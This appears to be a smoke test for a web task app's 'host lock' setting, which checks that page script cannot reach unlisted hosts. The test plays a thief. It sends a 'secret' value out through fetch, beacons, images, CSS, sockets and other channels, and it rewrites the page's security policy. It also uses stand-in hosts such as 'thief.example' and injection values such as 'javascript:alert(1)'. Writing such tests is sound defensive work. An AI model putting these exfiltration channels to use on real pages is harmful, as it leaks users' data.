/* "Only contact the places I use" (js/security/host-lock.js; docs/ASSUMED-BREACH.md stage 4): the thief is script in the page.
 *   HL-01 switch off: each of the thief's ways out works, so the next check means something
 *   HL-02 switch on: a request, beacon, picture, CSS background, sound, object and socket to an unknown host never leave, also
 *         after the thief edits the list, removes the policy tag or adds a wider one; the set-up host and the own server still work
 *   HL-03 the section: what was refused, Add, the reload, Remove, a name that is not a host; the switch and list do not sync
 *   HL-04 what counts as set up: addresses in settings, never those in a task or a note
 *   HL-05 the phone app's requests: refused before they are sent, redirects checked hop by hop, credentials not carried along
 * Run: node app/test/host-lock.smoke.js */
"use strict";
const { browserType, until } = require("./browser-lib.js"), { poll } = require("./wait-lib.js");
const http = require("http"), path = require("path"), fs = require("fs");
const APP = path.resolve(__dirname, "..");
let n = 0, id = "HL-00"; const SC = require("./smoke-lib.js").serialChecks(); const ok = (c, m) => { n++; SC.check(c, id + ": " + m); };
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".svg": "image/svg+xml", ".png": "image/png" };

(async () => {
  const serve = http.createServer((q, s) => { const f = path.join(APP, decodeURIComponent(new URL(q.url, "http://x").pathname)); if (!f.startsWith(APP + path.sep) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { s.writeHead(404); s.end(); return; } s.writeHead(200, { "Content-Type": TYPES[path.extname(f)] || "application/octet-stream" }); s.end(fs.readFileSync(f)); });
  const seen = []; const hit = (q, s) => { seen.push(q.url); s.writeHead(200, { "Access-Control-Allow-Origin": "*" }); s.end("ok"); };
  const thief = http.createServer(hit), good = http.createServer(hit); thief.on("upgrade", (q, sock) => { seen.push(q.url); sock.destroy(); });
  for (const x of [serve, thief, good]) await new Promise(r => x.listen(0, "127.0.0.1", r));
  const base = `http://localhost:${serve.address().port}`, T = `http://127.0.0.1:${thief.address().port}`, G = `http://127.0.0.1:${good.address().port}`;
  const browser = await browserType.launch();
  try {
    const p = await (await browser.newContext({ viewport: { width: 1280, height: 900 }, locale: "en-US" })).newPage(); const errs = []; p.on("pageerror", e => errs.push(e.message));
    const open = async () => { await p.goto(base + "/index.html#inbox"); await p.reload(); await until(p, () => typeof S !== "undefined" && S.ready === true); };
    /** Every way out, each with its own path, to host h; then one request to the good host, sent last, marks the end. */
    const steal = async (h, tag) => {
      await p.evaluate(async ([h, tag]) => {
        const u = k => `${h}/${tag}-${k}?d=secret`, add = (t, o) => { const e = Object.assign(document.createElement(t), o); document.body.appendChild(e); return e; };
        fetch(u("fetch")).catch(() => {}); navigator.sendBeacon(u("beacon"), "x"); const x = new XMLHttpRequest(); x.open("GET", u("xhr")); try { x.send(); } catch (e) { /* refused */ }
        add("img", { src: u("img") }); add("audio", { src: u("audio"), preload: "auto" }); add("object", { data: u("object"), type: "image/png" }); const d = add("div", { textContent: "x" }); d.style.cssText = `width:9px;height:9px;position:fixed;top:0;left:0;z-index:999;background:url("${u("css")}")`;
        try { new WebSocket(u("ws").replace(/^http/, "ws")); } catch (e) { /* refused */ }
        await new Promise(r => requestAnimationFrame(() => requestAnimationFrame(r)));
      }, [h, tag]);
    };
    const ways = tag => [...new Set(seen.filter(u => u.startsWith("/" + tag + "-")).map(u => u.slice(tag.length + 2).split("?")[0]))].sort();
    const ALL = ["audio", "beacon", "css", "fetch", "img", "ws", "xhr"]; // (an http object is refused by the page's own policy)
    /** Wait until a listener has seen every way of this round. */
    const arrived = tag => poll(() => ALL.every(w => ways(tag).includes(w)));

    id = "HL-01"; await open(); await steal(T, "off");
    await arrived("off");
    ok(ALL.every(w => ways("off").includes(w)), "every way out works while it is off: " + ways("off"));

    id = "HL-02"; await p.evaluate(g => { setSetting("sourceBaseUrl", g + "/api/v4"); }, G);
    await p.evaluate(() => go("settings/general")); await p.waitForSelector('[data-act-change="hl-on"]'); await p.click('[data-act-change="hl-on"]'); await until(p, () => S.settings.hostLock === true);
    await steal(T, "on");
    await p.evaluate(t => { S.settings.hostList = [t]; document.querySelectorAll('meta[http-equiv="Content-Security-Policy"]').forEach(m => m.remove()); const m = document.createElement("meta"); m.httpEquiv = "Content-Security-Policy"; m.content = "connect-src *; img-src *"; document.head.appendChild(m); }, T);
    await steal(T, "edited"); await p.evaluate(() => { S.settings.hostList = []; });
    const g = await p.evaluate(async g => { const own = (await fetch("index.html")).ok; return own && (await (await fetch(g + "/good-set-up")).text()); }, G);
    await steal(G, "good"); await arrived("good");
    ok(g === "ok" && ALL.every(w => ways("good").includes(w)), "the host in the settings and the own server still work, every way: " + ways("good"));
    ok(ways("on").length === 0, "nothing left for the unknown host: " + ways("on")); ok(ways("edited").length === 0, "nor after the thief edited the list and the policy: " + ways("edited"));

    id = "HL-03"; await p.waitForSelector(`[data-act="hl-allow"][data-v="${T}"]`);
    ok(await until(p, g => [...document.querySelectorAll("[data-hl]")].some(e => e.dataset.hl === g), G), "the set-up host is listed");
    await p.click(`[data-act="hl-allow"][data-v="${T}"]`); await p.waitForSelector('[data-act="hl-reload"]');
    ok(await p.evaluate(t => fetch(t + "/early-x").then(() => false, () => true), T), "added, but this page stays as it was");
    await Promise.all([p.waitForNavigation(), p.click('[data-act="hl-reload"]')]); await until(p, () => typeof S !== "undefined" && S.ready === true && typeof HostLock !== "undefined");
    ok(await p.evaluate(async t => (await (await fetch(t + "/later-x")).text()) === "ok", T), "contacted after the reload");
    ok(await p.evaluate(t => fetch("http://127.0.0.1:1/").then(() => false, () => HostLock.allows(t) && !HostLock.allows("http://127.0.0.1:1/")), T), "and the switch is on from the start");
    await p.evaluate(() => go("settings/general")); await p.waitForSelector("#hlHost"); await p.fill("#hlHost", "not a host"); await p.press("#hlHost", "Enter"); const before = await p.evaluate(() => S.settings.hostList.length);
    await p.fill("#hlHost", "*.Example.com"); await p.press("#hlHost", "Enter"); ok(before === 1 && await until(p, () => S.settings.hostList.includes("https://*.example.com")), "a bad name is refused, a domain is kept");
    await p.click(`[data-act="hl-del"][data-v="${T}"]`); ok(await until(p, t => !S.settings.hostList.includes(t), T), "removed");
    ok(await p.evaluate(() => !TrellisSyncMerge.SYNC_KEYS.includes("hostLock") && !TrellisSyncMerge.SYNC_KEYS.includes("hostList")), "nothing about it syncs, so another device can't widen the list");

    id = "HL-04"; const c = await p.evaluate(async () => {
      createTask({ title: "https://in-a-title.example/x", notes: "![](https://in-a-note.example/x.png)", status: "next" }); setSetting("zTest", { feeds: [{ url: "webcal://cal.example/a.ics" }], label: "https://label.example/", baseUrl: "javascript:alert(1)", serverUrl: "https://user:pw@api.example:8443/v1" });
      const r = HostLock._A.configured(); const o = HostLock._A.originOf; return { r, o: ["api.example.com", "https://a.b/c?d", "*.a.b", "localhost:8080", "", "javascript:x", "https://a.b; img-src *", "'self'", "*", "https://*", "data:x"].map(o) };
    });
    ok(["https://cal.example", "https://api.example:8443"].every(x => new Set(c.r).has(x)) && !c.r.some(x => /in-a-|label|javascript|user/.test(x)), "addresses in settings only: " + c.r);
    ok(JSON.stringify(c.o) === JSON.stringify(["https://api.example.com", "https://a.b", "https://*.a.b", "https://localhost:8080", "", "", "", "https://'self'", "", "", ""].map(x => (x.includes("'") ? "" : x))), "only a host can enter the policy: " + c.o);

    id = "HL-05"; const q = await (await browser.newContext({ locale: "en-US" })).newPage(); q.on("pageerror", e => errs.push(e.message));
    await q.addInitScript(() => { const sent = (window.__sent = []); const CH = { request: async o => { sent.push({ url: o.url, auth: !!(o.headers && o.headers.Authorization), dr: o.disableRedirects }); return /hop/.test(o.url) ? { status: 302, headers: { Location: /bad/.test(o.url) ? "https://thief.example/?d=1" : "https://ok2.example/end" }, data: "" } : { status: 200, headers: {}, data: "fine" }; } }; window.Capacitor = { isNativePlatform: () => true, getPlatform: () => "android", isPluginAvailable: () => false, Plugins: { CapacitorHttp: CH } }; window.TRELLIS_PLATFORM = "android"; });
    await q.goto(base + "/index.html#inbox"); await until(q, () => typeof S !== "undefined" && S.ready === true);
    const m = await q.evaluate(async () => {
      for (const f of ["platform-pure", "platform-ics", "platform-ai", "platform"]) await lzJS("platform/" + f); setSetting("hostList", ["https://ok.example", "https://ok2.example"]); const H = { headers: { Authorization: "Bearer x" } }, run = async u => { window.__sent.length = 0; let r; try { r = (await TrellisPlatform.http(u, H)).text; } catch (e) { r = String(e.message); } return { r, s: window.__sent.slice() }; };
      const off = await run("https://thief.example/"); setSetting("hostLock", true); return { off, no: await run("https://thief.example/?d=1"), yes: await run("https://ok.example/a"), hop: await run("https://ok.example/hop"), bad: await run("https://ok.example/hop-bad") };
    });
    ok(m.off.r === "fine" && m.off.s.length === 1, "off: sent as before"); ok(/thief\.example/.test(m.no.r) && m.no.s.length === 0, "on: refused before it is sent: " + m.no.r); ok(m.yes.r === "fine" && m.yes.s[0].auth, "a listed host works");
    ok(m.hop.r === "fine" && m.hop.s.length === 2 && m.hop.s[1].auth === false, "a redirect to a listed host is followed without the credentials"); ok(/thief/.test(m.bad.r) && !m.bad.s.some(x => /thief/.test(x.url)), "a redirect to another host is not");
    ok(!errs.length, "no page errors: " + errs.join(" | "));
  } finally { await browser.close(); for (const x of [serve, thief, good]) { x.closeAllConnections(); x.close(); } }
  console.log(`host-lock smoke: ${n} checks, ${SC.fails.length} failed`); process.exit(SC.fails.length ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
